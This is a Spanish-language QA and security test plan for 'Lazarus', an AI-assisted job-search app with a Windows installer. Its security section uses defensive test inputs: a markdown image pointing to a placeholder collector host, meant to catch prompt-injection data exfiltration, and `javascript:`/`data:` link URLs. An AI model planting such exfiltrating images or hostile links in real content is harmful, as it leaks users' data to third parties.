# Plan de análisis funcional e integral — Lazarus

Objetivo: auditar la aplicación completa y validar que funciona de punta a punta, en sus tres
proveedores de IA (Claude, ChatGPT/Codex, Ollama), sus fuentes de empleo, el instalador de
Windows y los controles de seguridad de `FINDINGS.md`.

Cómo usar este plan: ejecutar por niveles (1 → 7). Cada caso tiene pasos y resultado esperado;
anotar OK / FALLA / N/A en la columna Estado. El nivel 1 es automático; del 2 al 7 es manual.

Leyenda de prioridad: **P1** bloqueante (si falla, no se libera), **P2** importante, **P3** menor.

---

## 0. Entornos y requisitos previos

| Entorno | Para qué | Requisitos |
|---|---|---|
| **Dev (Linux/Mac/Win)** | Regresión automática y pruebas funcionales rápidas | Python 3.12, `pip install -r requirements.txt`, `streamlit run app.py` |
| **Windows limpio** | Instalador, wizard de primera ejecución, rutas, procesos | VM o equipo Windows 10/11 sin Lazarus ni los CLI previos |
| **Cuentas/credenciales** | Integración real | Suscripción Claude y/o ChatGPT; Ollama instalado; claves Bright Data y Firecrawl |

Datos de prueba: un CV real en PDF y otro en DOCX; una URL de vacante válida y una con texto
pegado; un usuario de GitHub con repos públicos.

---

## 1. Regresión automática (P1)

Base de confianza antes de tocar nada manual.

| TC | Paso | Esperado | Estado |
|---|---|---|---|
| 1.1 | `pytest -q` en la raíz | 194 pruebas en verde | |
| 1.2 | `pytest tests/test_security.py -q` | Pasan los casos de SEC-001/002/007/011 | |
| 1.3 | `python -m py_compile` sobre `lazarus/*.py` y `views/*.py` | Sin errores de sintaxis | |

---

## 2. Pruebas funcionales por sección (P1/P2)

Correr la app en dev (`streamlit run app.py`) con un proveedor ya conectado.

### 2.1 Inicio / wizard de primera ejecución (P1)
| TC | Paso | Esperado |
|---|---|---|
| 2.1.1 | Abrir sin asistente conectado | Se muestra el wizard con estado de Claude / Codex / Ollama |
| 2.1.2 | Elegir un proveedor en el radio | Persiste la elección y re-evalúa el estado |
| 2.1.3 | Proveedor instalado y con sesión | La pantalla pasa a la de inicio normal (pasos CV → Buscar…) |
| 2.1.4 | Proveedor no instalado (Claude/Codex) | Botón **Instalar** (npm, contexto usuario) + enlace manual |
| 2.1.5 | Elegir Ollama sin Ollama corriendo | Mensaje claro + enlace de descarga + «Volver a comprobar» |

### 2.2 Mi CV (P1)
| TC | Paso | Esperado |
|---|---|---|
| 2.2.1 | Subir CV en PDF | Se interpreta el perfil (skills, experiencia) sin error |
| 2.2.2 | Subir CV en DOCX | Igual que PDF |
| 2.2.3 | Biblioteca de CVs: subir una segunda versión y «Usar» | Cambia el CV activo; el resto queda listado |
| 2.2.4 | Renombrar y borrar una versión | El nombre cambia; borrar deja activo otro CV |
| 2.2.5 | Importar skills desde GitHub (usuario válido) | Suma skills de lenguajes/temas y recalcula puntajes |
| 2.2.6 | Import con usuario inexistente o inválido | Error claro, sin romper la vista |

### 2.3 Buscar (P1)
| TC | Paso | Esperado |
|---|---|---|
| 2.3.1 | Búsqueda por puesto + país | Devuelve vacantes; muestra encontradas / analizadas / con afinidad |
| 2.3.2 | Guardar plantilla y relanzarla | Reproduce los filtros con un clic |
| 2.3.3 | Marcar una plantilla como monitoreada | Aparece en «Búsquedas monitoreadas» con fecha de revisión |
| 2.3.4 | «Revisar ahora» una monitoreada | Relanza y actualiza la fecha |
| 2.3.5 | Filtro de idioma y filtro por área | Se respetan (p. ej. tecnología no trae roles administrativos) |
| 2.3.6 | Repetir una búsqueda reciente | Pide confirmación antes de volver a consumir plan |

### 2.4 Vacantes (P1)
| TC | Paso | Esperado |
|---|---|---|
| 2.4.1 | Ver una vacante con afinidad | Muestra puntaje y razones legibles |
| 2.4.2 | Ocultar vacantes seleccionadas | Quedan ocultas en todas las búsquedas; reversible |
| 2.4.3 | Enlaces de la vacante | Abren el aviso original; nunca hay enlaces sin `http(s)` (SEC-007) |

### 2.5 CV a medida (P2)
| TC | Paso | Esperado |
|---|---|---|
| 2.5.1 | Pegar URL de una postulación | La analiza y genera el CV adaptado |
| 2.5.2 | Pegar el texto de una postulación | Igual que por URL |
| 2.5.3 | Chequeo ATS | Devuelve puntaje 0-100, keywords presentes/faltantes, formato y sugerencias |

### 2.6 Carta / Entrevista / Tutor / Mercado / Seguimiento (P2)
| TC | Paso | Esperado |
|---|---|---|
| 2.6.1 | Generar carta de presentación | Texto editable y descargable |
| 2.6.2 | Preparar entrevista por etapas | Devuelve preparación por etapa sin error |
| 2.6.3 | Simulacro de entrevista (texto) | Preguntas una a una, nota 0-100 y devolución; promedio al final |
| 2.6.4 | Guía de salario | Rango bruto con datos recientes + conversión aproximada a USD |
| 2.6.5 | Tutor y Mercado | Responden y renderizan sin error |

### 2.7 Configuración (P1)
| TC | Paso | Esperado |
|---|---|---|
| 2.7.1 | Cambiar de proveedor (Claude/Codex/Ollama) | La app aplica el cambio y re-chequea estado |
| 2.7.2 | Editar ruta del CLI / modelo / modelo económico | Se guarda y toma efecto |
| 2.7.3 | Cargar claves Bright Data / Firecrawl | Se guardan cifradas; Fuentes de empleo pasan a OK |

---

## 3. Integración (P1)

### 3.1 Proveedores de IA
| TC | Paso | Esperado |
|---|---|---|
| 3.1.1 | Con **Claude**: analizar una vacante | Devuelve JSON válido; en `claude -p` se agrega `--strict-mcp-config` si la versión lo soporta |
| 3.1.2 | Con **Codex**: analizar una vacante | Funciona; `codex exec` no falla por flags (`-a` solo si la versión lo soporta) |
| 3.1.3 | Con **Ollama**: analizar una vacante | Funciona con un modelo descargado; si el modelo chico rompe el JSON, el error es claro |
| 3.1.4 | Cambiar de proveedor a mitad de uso | Las siguientes tareas usan el nuevo proveedor |

### 3.2 Fuentes de empleo
| TC | Paso | Esperado |
|---|---|---|
| 3.2.1 | Portales directos (Get on Board, Himalayas, Remote OK, Remotive, Jobicy, WWR) | Traen vacantes; los fallos de una fuente no cortan las demás |
| 3.2.2 | Bright Data / Firecrawl | Enriquecen descripciones; respetan la caché (1 h / 6 h Remotive) |
| 3.2.3 | Restricciones geográficas | Excluye vacantes con país incompatible; marca las no confirmadas |

### 3.3 Datos y worker
| TC | Paso | Esperado |
|---|---|---|
| 3.3.1 | Primer arranque sin base | `db.py` crea el esquema; migraciones sin error |
| 3.3.2 | Tareas largas (búsqueda, análisis) | El worker no bloquea la UI; el spinner/estado avanza |
| 3.3.3 | Timestamps | Se muestran en hora local; se guardan en UTC |

---

## 4. Instalador de Windows (P1)

Probar en un **Windows limpio** (ideal: VM con snapshot para repetir).

| TC | Paso | Esperado |
|---|---|---|
| 4.1 | Ejecutar el `.exe` | Pide elevación (UAC); instala en `Archivos de programa`; **sin diálogos que corten la barra** |
| 4.2 | Finalizar e iniciar Lazarus | Abre el wizard de primera ejecución (nivel 2.1) |
| 4.3 | Camino Claude (ya instalado) | Preseleccionado, conecta sin «Falta instalar» |
| 4.4 | Camino Codex sin Codex | Botón Instalar en la app instala `@openai/codex` en el usuario y la app lo encuentra |
| 4.5 | Cierre de la app / reinstalación | Mata solo procesos bajo `$INSTDIR` (no proyectos ajenos homónimos) — SEC-010 |
| 4.6 | Actualizar sobre una versión previa | Conserva datos de `~/.lazarus`; reemplaza programa |
| 4.7 | Desinstalar | Quita programa, runtime y `clis`; no borra datos del usuario |

---

## 5. Seguridad — validación de `FINDINGS.md` (P1)

| TC | Hallazgo | Cómo validar | Esperado |
|---|---|---|---|
| 5.1 | **SEC-001** | Crear/usar una vacante cuya descripción contenga `![x](http://SERVIDOR/colector?d=test)`; abrir Vacantes / CV a medida / Entrevista / Tutor con un capturador escuchando | No se dispara ninguna petición saliente de imagen |
| 5.2 | **SEC-002** | Con un `.mcp.json` de usuario con un server de prueba, correr una tarea con Claude | El MCP del usuario no se carga (si la versión soporta `--strict-mcp-config`) |
| 5.3 | **SEC-003** | Revisar el log del instalador | `powershell/where/taskkill/cmd` se invocan con ruta completa |
| 5.4 | **SEC-007** | Guardar una vacante con URL `javascript:` o `data:` | La URL queda vacía / sin enlace clickeable |
| 5.5 | **SEC-011** | Instalar el CLI desde el wizard | `npm` corre como el usuario, no elevado; queda en el PATH del usuario |
| 5.6 | **SEC-005** | Revisar `.github/workflows/tests.yml` | Actions por SHA, `permissions: contents: read`, `persist-credentials: false` |
| 5.7 | **SEC-006** | Correr `installer/build.sh` | Verifica el SHA-256 del runtime antes de empaquetar |

Pendientes conocidos (no bloquean, documentados): SEC-004 (carpeta temporal en Linux multiusuario),
SEC-008 (sin login en la UI local), SEC-009 (modo debug guarda prompts).

---

## 6. Datos y privacidad (P1)

| TC | Paso | Esperado |
|---|---|---|
| 6.1 | Observar el tráfico durante una búsqueda | A portales/Bright Data/Firecrawl solo salen rol, ubicación y dominios — **nunca el CV** |
| 6.2 | Observar el tráfico durante un análisis | El CV solo va al asistente de IA elegido; con Ollama no sale del equipo |
| 6.3 | Revisar `~/.lazarus` | Base SQLite, logs y claves cifradas; nada sensible en el repo ni en el instalador |
| 6.4 | Activar modo debug (SEC-009) | Queda claro que guarda prompts; al desactivar conviene borrar `logs/debug` |

---

## 7. No funcional (P2/P3)

| TC | Área | Esperado |
|---|---|---|
| 7.1 | **Costo/tokens** | El pre-filtro por reglas + tope `max_analyze` limitan cuántas vacantes analiza la IA; el modelo económico (Haiku) se usa en el alto volumen |
| 7.2 | **Resiliencia** | Caída de una fuente o timeout del asistente no tumba la app; error legible |
| 7.3 | **Idioma/zona horaria** | Filtro de idioma correcto; horas en local |
| 7.4 | **Rendimiento** | Una búsqueda típica termina en tiempo razonable; la UI no se congela |
| 7.5 | **Compatibilidad de CLI** | Probar con versiones distintas de `codex`/`claude` (detección de flags por `--help`) |

---

## Criterios de aceptación (gate)

- **Nivel 1 (regresión): 194/194 en verde.** Bloqueante.
- **P1 de niveles 2–6 sin FALLA.** Bloqueante.
- Instalador: 4.1–4.4 OK en Windows limpio. Bloqueante.
- Seguridad: 5.1, 5.4, 5.5, 5.6, 5.7 OK; 5.2/5.3 según versión/entorno.
- P2/P3 con FALLA: se registran como issues, no bloquean si hay workaround.

## Limitaciones de esta prueba

- El instalador y el wizard requieren un Windows real; no se pueden validar desde Linux/CI.
- SEC-001 y SEC-002 necesitan un capturador de red y una versión de CLI que soporte los flags.
- La calidad de las fuentes (Bright Data/Firecrawl/portales) depende de terceros y puede variar.
